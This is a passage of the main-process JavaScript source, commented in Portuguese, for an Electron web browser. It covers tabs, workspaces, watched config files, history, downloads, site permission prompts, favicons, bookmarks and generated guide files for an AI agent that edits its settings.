// Processo principal: janela, espacos, abas (uma WebContentsView por aba), menu de teclas e a vigia dos arquivos de config/.
// Roda igual no macOS, Windows e Linux: so usa caminhos do `path`, atalhos "CommandOrControl" e nada especifico de sistema.
const { app, BrowserWindow, WebContentsView, ipcMain, Menu, session, shell, nativeTheme } = require("electron");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const { pathToFileURL } = require("node:url");
const { resolve, permitida, validaAjustes, validaTeclas, limpaEstado, estadoFuturo, ESTADO_VERSAO, checaConfig, ACOES: LISTA_ACOES, ACOES_DESC, CAMPOS_AJUSTES, TECLA_EMERGENCIA } = require("./url.js");
const { gerarGuia, schemaAjustes, schemaTeclas, schemaPlugin } = require("./guia.js");
const criaPlugins = require("./pluginhost.js");
const criaAgente = require("./agentehost.js");
const criaTerminais = require("./terminalhost.js");
const criaBoosts = require("./boostshost.js");
const criaArquivo = require("./arquivohost.js");
const criaNotas = require("./notashost.js");
const criaSeguranca = require("./segurancahost.js");
const AQ = require("./arquivo.js");
const { novaChave, chaveOk } = require("./selos.js");
const { mimeValido, paraDataUrl, chave, dataUrlOk, LIMITE: LIMITE_FAV } = require("./favicon.js");
const { API_INTERFACE, comPadroes, atalhosFaltando, escolheInterface, requisicaoDaInterface } = require("./camadas.js");
const { buscaHistorico, apara } = require("./historico.js");
const { nomeSeguro, unico } = require("./downloads.js");
const { limpaMarcadores, alterna, VERSAO: MARC_VERSAO } = require("./marcadores.js");
const criaImportador = require("./importhost.js");
const { fundeMarcadores, fundeHistorico } = require("./importar.js");
const { VERSAO: PERM_VERSAO, PEDE, LIBERADAS, origemDe, textoPedido, decisao, limpaPermissoes } = require("./permissoes.js");

const TESTE = process.argv.includes("--teste"), MEDIR = process.argv.includes("--medir"), CHECK = process.argv.includes("--check"), CLONAR = process.argv.includes("--clonar-interface");
// Pasta de configuracao do USUARIO (o agente edita aqui). Teste e medicao usam uma pasta temporaria: nunca tocam na sua.
const CONFIG = process.env.NAVEGADOR_HOME || ((TESTE || MEDIR) ? fs.mkdtempSync(path.join(os.tmpdir(), "navegador-cfg-")) : path.join(os.homedir(), ".config", "navegador"));
// Teste e medicao nunca tocam no seu estado de verdade (espacos e abas fixas).
if (process.env.NAVEGADOR_DADOS) app.setPath("userData", process.env.NAVEGADOR_DADOS);
else if (TESTE || MEDIR) app.setPath("userData", fs.mkdtempSync(path.join(os.tmpdir(), "navegador-")));
if (TESTE || MEDIR) app.setPath("downloads", fs.mkdtempSync(path.join(os.tmpdir(), "navegador-dl-")));

// So em teste/medicao: o Chromium para de atualizar o layout de uma janela COBERTA por outra, e o autoteste mede posicoes. Com duas instancias (ou o usuario usando a maquina) isso o fazia falhar.
// No uso real o comportamento continua o normal (janela coberta economiza trabalho).
if (TESTE || MEDIR) { app.commandLine.appendSwitch("disable-backgrounding-occluded-windows"); app.commandLine.appendSwitch("disable-renderer-backgrounding"); app.commandLine.appendSwitch("disable-features", "CalculateNativeWinOcclusion"); }
const MAC = process.platform === "darwin";
const CORES = ["#7c7cf5", "#f5a623", "#34c759", "#ff5c8a", "#4cc9f0", "#b07cf5"];
let win, abas = [], ativa = null, proxId = 1, area = { x: 0, y: 80, width: 800, height: 600 };
let cfg = { ajustes: null, teclas: null, css: "" };
// Chave dos selos de aprovacao: na pasta de DADOS do app, FORA da pasta de configuracao em que o agente de IA escreve (modo 0600).
const ARQ_CHAVE = () => path.join(app.getPath("userData"), "chave-de-selo");
function chaveDeSelo(criar = true) {
  try { const c = fs.readFileSync(ARQ_CHAVE(), "utf8").trim(); if (chaveOk(c)) return c; } catch { /* ainda nao existe */ }
  if (!criar) return null;
  const nova = novaChave(); fs.mkdirSync(path.dirname(ARQ_CHAVE()), { recursive: true }); fs.writeFileSync(ARQ_CHAVE(), nova, { mode: 0o600 }); return nova;
}
let plugins = null, importador = null, agente = null, terminais = null, boosts = null, arquivo = null, notas = null, seguranca = null;   // criados quando a janela abre
let espacos = [], espaco = null, paleta = false;   // paleta = barra de comandos aberta (a pagina some, porque a view nativa cobriria a interface)

// ---------------------------------------------------------------- pasta de config: semeada com o padrao, e guia do agente reescrito a cada inicio
const ARQS_CONFIG = ["ajustes.json", "teclas.json", "estilo.css"];
function semeia() {   // copia o padrao so do que FALTA: nunca sobrescreve o que o usuario (ou o agente) editou
  fs.mkdirSync(CONFIG, { recursive: true });
  for (const n of ARQS_CONFIG) if (!fs.existsSync(path.join(CONFIG, n))) fs.copyFileSync(path.join(__dirname, "defaults", n), path.join(CONFIG, n));
}
function escreveGuia() {   // arquivos GERADOS (iguais aos do Herdr): refletem o que o codigo aceita, e por isso nunca ficam desatualizados
  const grava = (rel, texto) => { const p = path.join(CONFIG, rel); fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, texto); };
  const css = fs.readFileSync(path.join(__dirname, "shell", "base.css"), "utf8");
  let usuarioTeclas = {}, padraoTeclas = {};
  try { usuarioTeclas = JSON.parse(fs.readFileSync(path.join(CONFIG, "teclas.json"), "utf8")); } catch { /* sem teclas validas: tudo conta como faltando */ }
  try { padraoTeclas = JSON.parse(fs.readFileSync(path.join(__dirname, "defaults", "teclas.json"), "utf8")); } catch { /* sem padrao */ }
  grava("AGENTS.md", gerarGuia({ home: CONFIG, acoes: ACOES_DESC, campos: CAMPOS_AJUSTES, css, versao: app.getVersion(), atalhosFaltando: atalhosFaltando(padraoTeclas, usuarioTeclas),
    temInterface: fs.existsSync(path.join(CONFIG, "interface")), apiInterface: API_INTERFACE, pluginsInstalados: plugins ? plugins.listar() : [] }));
  grava("CLAUDE.md", "# Instruções\n\nLeia `AGENTS.md`, nesta pasta. Ele é escrito pelo Navegador a cada início e descreve tudo o que você pode mudar.\n");
  grava("schema/ajustes.schema.json", JSON.stringify(schemaAjustes(CAMPOS_AJUSTES), null, 2) + "\n");
  grava("schema/teclas.schema.json", JSON.stringify(schemaTeclas(ACOES_DESC), null, 2) + "\n");
  grava("schema/plugin.schema.json", JSON.stringify(schemaPlugin(), null, 2) + "\n");
  const exemplos = path.join(__dirname, "exemplos");   // modelos de plugin, para o agente copiar
  const copia = (d, rel) => { for (const e of fs.readdirSync(d, { withFileTypes: true })) e.isDirectory() ? copia(path.join(d, e.name), `${rel}/${e.name}`) : grava(`${rel}/${e.name}`, fs.readFileSync(path.join(d, e.name), "utf8")); };
  if (fs.existsSync(exemplos)) copia(exemplos, "referencia/exemplos");
  for (const velho of ["referencia/base.css", "referencia/index.html"]) fs.rmSync(path.join(CONFIG, velho), { force: true });   // gerados por versoes antigas
  for (const n of fs.readdirSync(path.join(__dirname, "shell"))) grava(`referencia/interface/${n}`, fs.readFileSync(path.join(__dirname, "shell", n), "utf8"));   // a interface padrao DESTA versao, para comparar com um clone
  const nomes = [...fs.readFileSync(path.join(__dirname, "preload.js"), "utf8").matchAll(/\b([a-zA-Z]+):\s*(?:\([^)]*\)|[a-zA-Z_]+)\s*=>/g)].map(m => m[1]);   // toda `nome: (...) =>` do preload
  grava("referencia/nav-api.md", `# window.nav (API da interface, versão ${API_INTERFACE})\n\nGerado de preload.js. Funções que começam com \`ao\` registram um ouvinte; as demais enviam um comando ao navegador, que **valida tudo** do lado dele.\n\n${[...new Set(nomes)].map(n => "- `nav." + n + "`").join("\n")}\n`);
}
// ---------------------------------------------------------------- interface: a padrao (do programa) ou um clone do usuario (nunca atualizado)
const DIR_INTERFACE = () => path.join(CONFIG, "interface");
let interfaceAtual = { usar: "padrao" };
function infoInterface() {
  const dir = DIR_INTERFACE(); let manifesto = null;
  try { manifesto = JSON.parse(fs.readFileSync(path.join(dir, "interface.json"), "utf8")); } catch { /* ausente ou ruim: escolheInterface decide */ }
  return escolheInterface({ temDir: fs.existsSync(dir), temIndex: fs.existsSync(path.join(dir, "index.html")), manifesto });
}
const arquivoInterface = () => interfaceAtual.usar === "usuario" ? path.join(DIR_INTERFACE(), "index.html") : path.join(__dirname, "shell", "index.html");
let sigI = "";   // assinatura da pasta interface/ no ultimo carregamento: UM so lugar, para a vigia nao recarregar uma segunda vez o que ja foi recarregado
function carregaInterface() { interfaceAtual = infoInterface(); sigI = assinaturaInterface(); return win.loadFile(arquivoInterface()); }
function clonaInterface() {   // copia a interface padrao para a pasta do usuario. Nunca sobrescreve.
  const dir = DIR_INTERFACE();
  if (fs.existsSync(dir)) throw new Error(`${dir} já existe: renomeie ou apague antes (nunca sobrescrevo o que é seu)`);
  fs.mkdirSync(dir, { recursive: true });
  for (const n of fs.readdirSync(path.join(__dirname, "shell"))) fs.copyFileSync(path.join(__dirname, "shell", n), path.join(dir, n));
  fs.writeFileSync(path.join(dir, "interface.json"), JSON.stringify({ api: API_INTERFACE, clonadoDe: { versao: app.getVersion() } }, null, 2) + "\n");
}
const assinaturaInterface = () => assinaturaDir(DIR_INTERFACE());
function assinaturaDir(dir) {   // muda quando um arquivo da pasta e criado, editado ou apagado
  if (!fs.existsSync(dir)) return "";
  const lista = []; const anda = d => { for (const e of fs.readdirSync(d, { withFileTypes: true })) { const p = path.join(d, e.name); if (lista.length > 400) return; e.isDirectory() ? anda(p) : lista.push(`${p}:${fs.statSync(p).mtimeMs}:${fs.statSync(p).size}`); } };
  try { anda(dir); } catch { return "erro"; }
  return lista.join("|");
}
// Saida de emergencia (tecla fixa, fora do teclas.json): guarda a config atual como *.reset-<hora> e volta ao padrao.
function repoeConfig() {
  const t = Date.now();
  for (const n of ARQS_CONFIG) { const p = path.join(CONFIG, n); if (fs.existsSync(p)) fs.renameSync(p, `${p}.reset-${t}`); }
  const dirI = DIR_INTERFACE(), tinhaClone = fs.existsSync(dirI);
  if (tinhaClone) fs.renameSync(dirI, `${dirI}.reset-${t}`);   // o clone da interface tambem vai de lado (nada e apagado)
  semeia();
  carregaConfig();
  if (win && tinhaClone) carregaInterface();
}

// ---------------------------------------------------------------- config (arquivos que o agente edita)
function le(nome) { return fs.readFileSync(path.join(CONFIG, nome), "utf8"); }
function carregaConfig() {
  const erros = [];
  const novo = { ...cfg };
  try { const a = JSON.parse(le("ajustes.json")); const e = validaAjustes(a); e ? erros.push(`ajustes.json: ${e}`) : (novo.ajustes = comPadroes(CAMPOS_AJUSTES, a)); } catch (e) { erros.push(`ajustes.json: ${e.message}`); }
  try { const t = JSON.parse(le("teclas.json")); const e = validaTeclas(t); e ? erros.push(`teclas.json: ${e}`) : (novo.teclas = t); } catch (e) { erros.push(`teclas.json: ${e.message}`); }
  try { novo.css = le("estilo.css"); } catch (e) { erros.push(`estilo.css: ${e.message}`); }
  marcaVista = marcas();
  nativeTheme.themeSource = { claro: "light", escuro: "dark", sistema: "system" }[novo.ajustes?.tema] || "dark";   // vale para a interface e para o prefers-color-scheme dos sites
  cfg = novo;   // so o que passou na validacao muda; o resto fica na ultima versao boa
  const arq = path.join(CONFIG, "erro.txt");
  if (erros.length) fs.writeFileSync(arq, erros.join("\n") + "\n"); else fs.rmSync(arq, { force: true });
  montaMenu();
  if (win && !win.isDestroyed() && !win.webContents.isDestroyed()) win.webContents.send("config", { ajustes: cfg.ajustes, css: cssTotal(), erros: interfaceAtual.aviso ? [...erros, interfaceAtual.aviso] : erros });   // o aviso da interface nao e erro de config: so aparece, nao vai para erro.txt
}
const marcas = () => ARQS_CONFIG.map(n => { try { return fs.statSync(path.join(CONFIG, n)).mtimeMs; } catch { return 0; } }).join(",");
let marcaVista = "";
// O CSS de plugins vem ANTES do da pessoa: o estilo.css dela sempre vence.
const cssTotal = () => (plugins ? plugins.css() + "\n" : "") + cfg.css;
let janelaFechada = false;
function vigia() {
  let t;
  fs.watch(CONFIG, (_ev, nome) => { if (nome === "erro.txt") return; clearTimeout(t); t = setTimeout(() => { if (!janelaFechada) carregaConfig(); }, 150); });
  // fs.watch perde eventos de vez em quando (macOS, Windows, pastas sincronizadas): conferir as datas a cada 1 s garante que a edicao sempre chega
  sigI = assinaturaInterface(); let sigP = "";
  setInterval(() => { if (janelaFechada) return; fechaPaineisInvalidos(); if (plugins) { const np = assinaturaDir(plugins.DIR) + (fs.existsSync(plugins.ARQ_LOCK) ? fs.statSync(plugins.ARQ_LOCK).mtimeMs : ""); if (np !== sigP) { sigP = np; plugins.carregaTodos(); carregaConfig(); plugins.reaprova(); } }   // editar um plugin instalado o DESLIGA ate a pessoa revisar (com a trava ligada); no modo automatico ele volta a valer sozinho
    boosts?.checa(); if (marcas() !== marcaVista) carregaConfig(); const n = assinaturaInterface(); if (n !== sigI) { sigI = n; carregaInterface().then(() => carregaConfig()).catch(() => {}); } }, 1000);   // editar, criar ou apagar a interface do usuario a recarrega
}

// ---------------------------------------------------------------- estado que persiste: espacos e abas fixas (userData/estado.json)
const ARQ_ESTADO = () => path.join(app.getPath("userData"), "estado.json");
function carregaEstado() {
  let d = null;
  try {
    const cru = JSON.parse(fs.readFileSync(ARQ_ESTADO(), "utf8"));
    if (estadoFuturo(cru)) fs.copyFileSync(ARQ_ESTADO(), `${ARQ_ESTADO()}.versao-futura-${Date.now()}`);   // de uma versao mais nova: guarda de lado em vez de sobrescrever
    d = limpaEstado(cru);
  } catch { /* primeira vez ou arquivo ruim: comeca do zero */ }
  espacos = d?.espacos || [{ id: 1, nome: "Principal", cor: CORES[0], fixas: [] }];
  espaco = d?.espacoAtivo ?? espacos[0].id;
  for (const e of espacos) for (const f of e.fixas) {   // fixa nasce dormindo: aparece na barra sem gastar memoria ate voce clicar
    const fx = { id: proxId++, view: null, titulo: f.titulo || f.url, url: f.url, favicon: f.favicon, faviconData: "", carregando: false, ultimoUso: 0, dormindo: true, fixa: true, espaco: e.id };
    abas.push(fx);
    setImmediate(() => carregaIcone(fx, session.fromPartition(particaoDe(e.id))));   // do cache em disco quando ha; senao busca uma vez
  }
}
// ---------------------------------------------------------------- historico (userData/historico.jsonl, so neste computador)
const hist = new Map();   // endereco -> { url, titulo, t }
const ARQ_HIST = () => path.join(app.getPath("userData"), "historico.jsonl");
function carregaHistorico() {
  let linhas = [];
  try { linhas = fs.readFileSync(ARQ_HIST(), "utf8").split("\n").slice(-30000); } catch { return; }
  for (const l of linhas) {
    try { const e = JSON.parse(l); if (/^https?:\/\//.test(e.url) && Number.isFinite(e.t)) hist.set(e.url, { url: e.url, titulo: String(e.titulo || "").slice(0, 200), t: e.t }); } catch { /* linha ruim: ignora */ }
  }
  apara(hist);
  try { fs.writeFileSync(ARQ_HIST(), [...hist.values()].map(e => JSON.stringify(e)).join("\n") + (hist.size ? "\n" : "")); } catch { /* sem compactar */ }   // compacta: o arquivo e um log, e a ultima linha de cada endereco vale
}
function registraVisita(url, titulo) {
  if (cfg.ajustes?.historico === false || !/^https?:\/\//.test(url)) return;
  const e = { url, titulo: String(titulo || "").slice(0, 200), t: Date.now() };
  hist.set(url, e);
  fs.appendFile(ARQ_HIST(), JSON.stringify(e) + "\n", () => {});
}

// ---------------------------------------------------------------- downloads (sempre na pasta Downloads do sistema, sem janela de pergunta)
const downloads = []; let proxDl = 1; const sessoesLigadas = new WeakSet();
const enviaDownloads = () => win?.webContents.send("downloads", downloads.map(({ item, ...d }) => d));
// ---------------------------------------------------------------- permissoes de sites (camera, microfone, localizacao, notificacoes...)
// O Electron aprova TUDO se ninguem tratar. Aqui: o que nao expoe a pessoa e liberado; o que ela pode decidir vira um pedido na lateral;
// o resto e negado calado. A decisao "lembrar" fica por site em permissoes.json.
let sitesPerm = {}; const pedidos = []; let pedidoAtual = null, proxPed = 1;
const ARQ_PERM = () => path.join(app.getPath("userData"), "permissoes.json");
function carregaPermissoes() { try { sitesPerm = limpaPermissoes(JSON.parse(fs.readFileSync(ARQ_PERM(), "utf8"))); } catch { sitesPerm = {}; } }
function salvaPermissoes() { try { fs.writeFileSync(ARQ_PERM(), JSON.stringify({ versao: PERM_VERSAO, sites: sitesPerm }, null, 2)); } catch (e) { console.error("nao salvou permissoes:", e.message); } }
function mostraPedido() {
  if (pedidoAtual || !pedidos.length) return;
  pedidoAtual = pedidos.shift();
  win?.webContents.send("permissao-pedido", { id: pedidoAtual.id, texto: pedidoAtual.texto });
}
function respondePedido(permitir, lembrar) {
  const p = pedidoAtual; if (!p) return;
  pedidoAtual = null;
  try { p.cb(permitir); } catch { /* a pagina ja foi fechada */ }
  if (lembrar) { (sitesPerm[p.origem] ||= {})[p.permissao] = permitir ? "allow" : "deny"; salvaPermissoes(); }
  win?.webContents.send("permissao-pedido", null);
  mostraPedido();
}
function pedePermissao(wc, permissao, cb, det) {
  if (LIBERADAS.has(permissao)) return cb(true);
  const origem = origemDe(det?.requestingUrl || wc.getURL());
  if (!origem || !(permissao in PEDE)) return cb(false);                  // sem origem http(s) ou permissao que nao pedimos: nega calado
  const d = decisao(sitesPerm, origem, permissao);
  if (d) return cb(d === "allow");
  if (pedidos.length >= 5) return cb(false);                               // pagina que insiste nao enche a fila
  const p = { id: proxPed++, origem, permissao, cb, wc, texto: textoPedido(origem, permissao, det?.mediaTypes) };
  pedidos.push(p);
  wc.once("destroyed", () => {                                             // aba fechada ou dormindo: o pedido some
    const i = pedidos.indexOf(p); if (i >= 0) pedidos.splice(i, 1);
    if (pedidoAtual === p) { pedidoAtual = null; win?.webContents.send("permissao-pedido", null); mostraPedido(); }
  });
  mostraPedido();
}
function ligaDownloads(ses) {   // uma vez por sessao (cada espaco tem a sua)
  if (sessoesLigadas.has(ses)) return;
  sessoesLigadas.add(ses);
  ses.setPermissionRequestHandler(pedePermissao);
  ses.setPermissionCheckHandler((_wc, permissao, origemReq) => LIBERADAS.has(permissao) || (permissao in PEDE && decisao(sitesPerm, origemDe(origemReq) || "", permissao) === "allow"));
  ses.on("will-download", (_e, item) => {
    const dir = app.getPath("downloads");
    try { fs.mkdirSync(dir, { recursive: true }); } catch { /* o setSavePath avisa */ }
    const nome = unico(dir, nomeSeguro(item.getFilename()), fs.existsSync);   // o nome vem do site: nunca sai da pasta
    const d = { id: proxDl++, nome, caminho: path.join(dir, nome), recebido: 0, total: item.getTotalBytes(), estado: "baixando", item };
    item.setSavePath(d.caminho);
    downloads.unshift(d); if (downloads.length > 20) downloads.pop();
    item.on("updated", () => { d.recebido = item.getReceivedBytes(); d.total = item.getTotalBytes(); enviaDownloads(); });
    item.once("done", (_ev, estado) => { d.estado = estado === "completed" ? "concluido" : estado === "cancelled" ? "cancelado" : "falhou"; d.recebido = item.getReceivedBytes(); enviaDownloads(); });
    enviaDownloads();
  });
}

// ---------------------------------------------------------------- icones dos sites: o MAIN os busca; a interface nao tem rede
const favCache = new Map(); const DIR_FAV = () => path.join(app.getPath("userData"), "favicons");
async function dadosFavicon(url, ses) {   // devolve um data: de imagem, ou "" (sem icone)
  if (favCache.has(url)) return favCache.get(url);
  const arq = path.join(DIR_FAV(), chave(url) + ".json");
  try { const d = JSON.parse(fs.readFileSync(arq, "utf8")).data; if (dataUrlOk(d)) { favCache.set(url, d); return d; } } catch { /* sem cache */ }
  try {
    const r = await ses.fetch(url, { signal: AbortSignal.timeout(5000) });
    const mime = r.ok ? mimeValido(r.headers.get("content-type")) : null;
    if (!mime || Number(r.headers.get("content-length") || 0) > LIMITE_FAV) return "";
    const leitor = r.body.getReader(), partes = []; let total = 0;
    for (;;) { const { done, value } = await leitor.read(); if (done) break; total += value.length; if (total > LIMITE_FAV) { await leitor.cancel(); return ""; } partes.push(value); }   // teto mesmo sem content-length
    const data = paraDataUrl(mime, Buffer.concat(partes));
    favCache.set(url, data);
    try { fs.mkdirSync(DIR_FAV(), { recursive: true }); fs.writeFileSync(arq, JSON.stringify({ url, data })); } catch { /* sem gravar cache */ }
    return data;
  } catch { return ""; }
}
function podaFavicons() {   // cache em disco: remove o que nao e usado ha 60 dias
  try { for (const f of fs.readdirSync(DIR_FAV())) { const p = path.join(DIR_FAV(), f); if (Date.now() - fs.statSync(p).mtimeMs > 60 * 86400000) fs.rmSync(p, { force: true }); } } catch { /* sem pasta ainda */ }
}
const carregaIcone = (a, ses) => { if (a.favicon) dadosFavicon(a.favicon, ses).then(d => { if (d && a.favicon) { a.faviconData = d; estado(); } }); };

// ---------------------------------------------------------------- marcadores (userData/marcadores.json; globais, nao por espaco)
let marcadores = [], marcados = new Set();
const ARQ_MARC = () => path.join(app.getPath("userData"), "marcadores.json");
function carregaMarcadores() { try { marcadores = limpaMarcadores(JSON.parse(fs.readFileSync(ARQ_MARC(), "utf8"))); } catch { marcadores = []; } marcados = new Set(marcadores.map(m => m.url)); }
function alternaMarcador() {   // sempre a pagina da aba ativa: a interface nao escolhe qual
  const a = abaAtiva(); if (!a) return;
  const r = alterna(marcadores, { url: a.url, titulo: a.titulo }, Date.now());
  marcadores = r.lista; salvaMarcadores();
  estado();
}
function salvaMarcadores() {
  marcados = new Set(marcadores.map(m => m.url));
  try { fs.writeFileSync(ARQ_MARC() + ".tmp", JSON.stringify({ versao: MARC_VERSAO, itens: marcadores }, null, 2)); fs.renameSync(ARQ_MARC() + ".tmp", ARQ_MARC()); } catch (e) { console.error("nao salvou marcadores:", e.message); }   // grava e troca: nunca deixa arquivo pela metade
}
function salvaHistorico() {   // reescreve o log inteiro (apos uma importacao), do mesmo jeito: arquivo temporario e renomear
  try { fs.writeFileSync(ARQ_HIST() + ".tmp", [...hist.values()].map(e => JSON.stringify(e)).join("\n") + (hist.size ? "\n" : "")); fs.renameSync(ARQ_HIST() + ".tmp", ARQ_HIST()); } catch (e) { console.error("nao salvou historico:", e.message); }
}

let salvando;
function salva() {
  clearTimeout(salvando);
  salvando = setTimeout(() => {
    const dados = { versao: ESTADO_VERSAO, espacoAtivo: espaco, espacos: espacos.map(e => ({ id: e.id, nome: e.nome, cor: e.cor,
      fixas: abas.filter(a => a.fixa && a.espaco === e.id).map(a => ({ url: a.url, titulo: a.titulo, favicon: a.favicon || "" })) })) };
    try { fs.mkdirSync(app.getPath("userData"), { recursive: true }); fs.writeFileSync(ARQ_ESTADO(), JSON.stringify(dados, null, 2)); } catch (e) { console.error("nao salvou o estado:", e.message); }
  }, 400);
}

// ---------------------------------------------------------------- menu = teclas.json
const HANDLERS = {
  "nova-aba": () => novaAba(), "fechar-aba": () => ativa && fechaAba(ativa),
  "foco-endereco": () => abrePaleta("atual"), "paleta-endereco": () => abrePaleta("atual"), "paleta-nova-aba": () => abrePaleta("nova"),
  "dividir-tela": () => abrePaleta("dividir"), "sair-divisao": () => saiDivisao(),
  "marcar-pagina": () => alternaMarcador(), "novo-terminal": () => abrePaleta("terminais"), "boosts": () => abrePaleta("boosts"), "abas-arquivadas": () => abrePaleta("arquivo"), "notas": () => abrePaleta("notas"), "configuracoes": () => win?.webContents.send("configuracoes-abrir"), "pedir-ao-agente": () => abrePaleta("agente"), "importar-dados": () => abrePaleta("importar"), "gerenciar-plugins": () => abrePaleta("plugins"), "instalar-plugin": () => abrePaleta("plugin-instalar"),
  "fixar-aba": () => ativa && fixaAba(ativa), "buscar-na-pagina": () => win.webContents.send("busca-abrir"), "espaco-proximo": () => vaiEspaco(1),
  "recarregar": () => ativaWC()?.reload(), "voltar": () => ativaWC()?.navigationHistory.goBack(), "avancar": () => ativaWC()?.navigationHistory.goForward(),
  "aba-proxima": () => vai(1), "aba-anterior": () => vai(-1), "inspecionar-interface": () => win.webContents.toggleDevTools(),
};
function montaMenu() {
  // No Windows e no Linux os atalhos do navegador usam Ctrl, e o terminal PRECISA de Ctrl+R/L/D/W/F...: com um terminal em foco o menu fica sem atalhos (so a saida de emergencia vale).
  const noTerminal = !MAC && abaAtiva()?.tipo === "terminal";
  const itens = Object.entries(cfg.teclas || {}).map(([tecla, acao]) => ({ label: acao, ...(noTerminal ? {} : { accelerator: tecla }), click: HANDLERS[acao] }));
  const edit = MAC ? [{ role: "appMenu" }] : [];
  const emergencia = { label: "Repor configuração padrão", accelerator: TECLA_EMERGENCIA, click: repoeConfig };   // fixa: o teclas.json nao a toca
  Menu.setApplicationMenu(Menu.buildFromTemplate([...edit, { label: "Navegador", submenu: [...itens, { type: "separator" }, emergencia] }, { role: "editMenu" }]));
}

// ---------------------------------------------------------------- abas
// Aba de TERMINAL nao e uma pagina de site: voltar, recarregar, "ir para" e buscar na pagina nao se aplicam (recarregar apagaria a sessao; "ir para" carregaria um site dentro do terminal).
const ativaWC = () => { const a = abas.find(x => x.id === ativa); return a && (a.tipo || "pagina") === "pagina" ? a.view?.webContents : undefined; };
const abaAtiva = () => abas.find(a => a.id === ativa);
function estado() {
  win?.webContents.send("abas", { ativa, espaco, divisao: divisao ? divisao.ids : null, espacos: espacos.map(({ id, nome, cor }) => ({ id, nome, cor })),
    abas: abas.map(a => ({ id: a.id, titulo: a.titulo, url: a.url, carregando: a.carregando, dormindo: a.dormindo, favicon: a.faviconData || "", tipo: a.tipo || "pagina", fixa: !!a.fixa, espaco: a.espaco, marcado: marcados.has(a.url) })) });
}
// Quais paginas estao na janela agora: nenhuma com a barra de comandos aberta, uma, ou duas lado a lado (divisao de tela).
let divisao = null;   // { ids: [esquerda, direita] } ou null
const naJanela = new Set();
const idsVisiveis = () => paleta ? [] : (divisao && divisao.ids.includes(ativa) ? divisao.ids : (ativa === null ? [] : [ativa]));
const viewDe = id => abas.find(a => a.id === id)?.view;
function posiciona() {
  const ids = idsVisiveis(), GAP = 6, W = Math.round(area.width), X = Math.round(area.x), Y = Math.round(area.y), H = Math.round(area.height);
  if (ids.length === 2) {
    const esq = Math.floor((W - GAP) / 2);
    viewDe(ids[0])?.setBounds({ x: X, y: Y, width: esq, height: H });
    viewDe(ids[1])?.setBounds({ x: X + esq + GAP, y: Y, width: W - esq - GAP, height: H });
  } else if (ids.length === 1) viewDe(ids[0])?.setBounds({ x: X, y: Y, width: W, height: H });
}
function sincroniza() {   // poe na janela exatamente as paginas que devem estar; as outras saem (a view nativa cobriria a interface)
  const quer = new Set(idsVisiveis().map(viewDe).filter(Boolean));
  for (const v of [...naJanela]) if (!quer.has(v)) { try { win.contentView.removeChildView(v); } catch { /* ja removida */ } naJanela.delete(v); }
  for (const v of quer) if (!naJanela.has(v)) { win.contentView.addChildView(v); try { v.setBorderRadius(10); } catch { /* versao sem suporte: canto reto */ } naJanela.add(v); }
  posiciona();
  if (!paleta) abaAtiva()?.view?.webContents.focus();
}
function desanexa(v) { if (v && naJanela.has(v)) { try { win.contentView.removeChildView(v); } catch { /* ja removida */ } naJanela.delete(v); } }
function dividir(idOutra) {
  const o = abas.find(x => x.id === idOutra), a = abaAtiva();
  if (!o || !a || o.id === a.id || o.espaco !== a.espaco) return;
  if (o.dormindo) acorda(o);
  divisao = { ids: [a.id, o.id] };
  sincroniza(); estado();
}
function saiDivisao() { if (!divisao) return; divisao = null; sincroniza(); estado(); }

// Cria (ou recria, ao acordar) a pagina de uma aba. Conteudo de site: sem Node, sem preload, isolado e em sandbox. Nada da interface vaza para ele.
const particaoDe = espaco => cfg.ajustes?.sessao_por_espaco === false ? "persist:principal" : `persist:espaco-${espaco}`;
function criaView(a) {
  // Sessao (cookies, logins) por espaco, como perfis; ajustes.sessao_por_espaco=false junta todos numa so.
  const particao = particaoDe(a.espaco);
  const view = new WebContentsView({ webPreferences: { sandbox: true, contextIsolation: true, nodeIntegration: false, webSecurity: true, partition: particao } });
  const wc = view.webContents;
  ligaDownloads(wc.session);
  a.view = view;
  wc.on("page-title-updated", (_e, t) => { a.titulo = t; estado(); if (a.fixa) salva(); });
  wc.on("page-favicon-updated", (_e, icones) => { const f = icones.find(i => /^https?:\/\//.test(i)); if (f) { a.favicon = f; a.faviconData = ""; carregaIcone(a, wc.session); if (a.fixa) salva(); } });   // a URL e guardada; o icone chega como data:
  wc.on("focus", () => { if (divisao?.ids.includes(a.id) && ativa !== a.id) { ativa = a.id; a.ultimoUso = Date.now(); estado(); } });   // clicar no outro lado da divisao o torna a aba ativa
  wc.on("found-in-page", (_e, r) => { if (a.id === ativa) win?.webContents.send("busca-resultado", { ativo: r.activeMatchOrdinal, total: r.matches }); });
  wc.on("did-start-loading", () => { a.carregando = true; estado(); });
  wc.on("did-stop-loading", () => { a.carregando = false; estado(); registraVisita(wc.getURL(), wc.getTitle()); });
  wc.on("dom-ready", () => boosts?.aplica(wc));   // Boosts: o CSS aprovado para este site (so CSS; some ao navegar e volta aqui)
  wc.on("did-navigate", (_e, u) => { a.url = u; estado(); });
  wc.on("did-navigate-in-page", (_e, u) => { a.url = u; estado(); });
  wc.on("will-navigate", (e, u) => { if (!permitida(u)) e.preventDefault(); });
  wc.setWindowOpenHandler(({ url: u }) => { if (permitida(u)) setImmediate(() => novaAba(u)); return { action: "deny" }; });
  return view;
}
function novaAba(entrada) {
  const url = resolve(entrada, cfg.ajustes?.busca) || cfg.ajustes?.inicio || "about:blank";
  const a = { id: proxId++, view: null, titulo: "Nova aba", url, favicon: "", carregando: true, ultimoUso: Date.now(), dormindo: false, fixa: false, espaco };
  criaView(a);
  abas.push(a);
  ativaAba(a.id);
  a.view.webContents.loadURL(url);
  return a;
}
function acorda(a) { criaView(a); a.dormindo = false; a.carregando = true; a.view.webContents.loadURL(a.url); }   // recarrega o endereco (shortcut: o historico de voltar/avancar da aba se perde ao dormir)
function ativaAba(id) {
  const nova = abas.find(x => x.id === id);
  if (!nova) return;
  if (divisao && !divisao.ids.includes(id)) divisao = null;   // ir para outra aba sai da divisao
  const velha = abaAtiva(); if (velha) velha.ultimoUso = Date.now();
  ativa = id;
  if (nova.espaco !== espaco) { espaco = nova.espaco; salva(); }
  if (nova.dormindo) acorda(nova);
  nova.ultimoUso = Date.now();
  sincroniza();
  if (!MAC && (nova.tipo === "terminal") !== ultimoEraTerminal) { ultimoEraTerminal = nova.tipo === "terminal"; montaMenu(); }
  estado();
}
let ultimoEraTerminal = false;
// Aba de TERMINAL: a pagina (xterm) e o pty sao criados pelo terminalhost; aqui so ganha lugar na barra lateral. Nunca dorme, nao e fixavel nem marcavel.
